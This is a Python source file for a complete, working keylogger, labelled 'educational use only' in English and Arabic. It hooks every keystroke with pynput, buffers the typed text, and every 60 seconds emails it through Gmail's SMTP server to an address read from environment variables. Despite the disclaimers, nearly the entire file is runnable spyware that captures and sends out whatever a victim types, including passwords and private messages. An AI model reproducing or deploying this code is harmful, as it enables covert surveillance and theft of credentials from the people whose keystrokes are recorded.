# ============================================================
# ⚠️  EDUCATIONAL USE ONLY / للاستخدام التعليمي فقط
# ============================================================
# See README.md and LICENSE for full disclaimer.
# راجع ملف README.md و LICENSE للاطلاع على إخلاء المسؤولية.
# ============================================================

"""
Improved educational keylogger.

This module is provided strictly as a learning exercise to
demonstrate: threading, event listeners (pynput), logging,
SMTP mail sending, environment variables, and safe coding
practices.

DO NOT use this to monitor anyone without their explicit,
written permission. Doing so is illegal in most countries.
"""

import os
import sys
import ssl
import time
import logging
import threading
import smtplib
from email.message import EmailMessage

import pynput.keyboard


# ---------- Configuration ----------
DEFAULT_TIMER = 60          # seconds between reports
DEFAULT_SMTP_HOST = "smtp.gmail.com"
DEFAULT_SMTP_PORT = 587
MAX_BUFFER_CHARS = 50_000   # prevents unbounded memory growth
LOG_FILE = "keylogger.log"


logging.basicConfig(
    filename=LOG_FILE,
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
)


class Keylogger:
    """Educational keylogger class."""

    def __init__(self, timer, email, password,
                 smtp_host=DEFAULT_SMTP_HOST,
                 smtp_port=DEFAULT_SMTP_PORT):
        self.log = []
        self.timer = timer
        self.email = email
        self.password = password
        self.smtp_host = smtp_host
        self.smtp_port = smtp_port
        self._running = False
        self._listener = None

    # ---------- Key processing ----------
    def process_keys(self, key):
        try:
            current_key = key.char
        except AttributeError:
            if key == pynput.keyboard.Key.space:
                current_key = " "
            else:
                current_key = f" [{key}] "
        self.add_to_log(current_key)

    def add_to_log(self, string):
        # Add safely, drop oldest if buffer grows too large
        if sum(len(x) for x in self.log) > MAX_BUFFER_CHARS:
            self.log = self.log[-1000:]
        self.log.append(string or "")

    def _flush_log(self):
        """Return current buffer as string and clear it."""
        data = "".join(self.log)
        self.log = []
        return data

    # ---------- Mail ----------
    def send_mail(self, message):
        if not message.strip():
            logging.info("Empty log — skipping mail.")
            return
        msg = EmailMessage()
        msg["Subject"] = "Keylogger Report (Educational)"
        msg["From"] = self.email
        msg["To"] = self.email
        msg.set_content(message)

        context = ssl.create_default_context()
        try:
            with smtplib.SMTP(self.smtp_host, self.smtp_port, timeout=30) as server:
                server.starttls(context=context)
                server.login(self.email, self.password)
                server.send_message(msg)
            logging.info("Mail sent successfully.")
        except Exception as e:
            logging.error(f"Mail sending failed: {e}")

    # ---------- Report loop ----------
    def report(self):
        message = self._flush_log()
        if message:
            self.send_mail("\n\n" + message)
        if self._running:
            timer = threading.Timer(self.timer, self.report)
            timer.daemon = True
            timer.start()

    # ---------- Lifecycle ----------
    def start(self):
        self._running = True
        self._listener = pynput.keyboard.Listener(on_press=self.process_keys)
        logging.info("Keylogger started.")
        with self._listener:
            self.report()
            self._listener.join()

    def stop(self):
        self._running = False
        if self._listener:
            self._listener.stop()
        logging.info("Keylogger stopped.")


if __name__ == "__main__":
    # Example usage (replace with your own credentials via env vars)
    email = os.getenv("KL_EMAIL")
    password = os.getenv("KL_PASSWORD")
    if not email or not password:
        print("Set KL_EMAIL and KL_PASSWORD environment variables.")
        sys.exit(1)

    kl = Keylogger(DEFAULT_TIMER, email, password)
    try:
        kl.start()
    except KeyboardInterrupt:
        kl.stop()
